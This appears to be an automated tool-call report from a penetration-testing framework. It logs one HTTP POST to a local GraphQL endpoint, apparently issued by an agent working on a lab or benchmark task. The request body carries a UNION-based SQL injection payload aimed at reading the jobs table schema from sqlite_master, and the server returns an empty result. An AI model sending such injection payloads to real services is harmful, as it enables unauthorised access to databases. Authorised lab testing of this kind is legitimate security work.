# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_extract_table_schema
- **Call ID**: 3Iia1DQsA1Y1qqoWl70oj0ID1Jd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT 1,2,(SELECT sql FROM sqlite_master WHERE type=''''table'''' AND name=''''jobs''''),4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (380 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 148

{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,(SELECT sql FROM sqlite_master WHERE type=''table'' AND name=''jobs''),4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 215ns, connect: 300.879µs, server: 7.338232ms, total: 8.111549ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-239484449.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:00:25 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
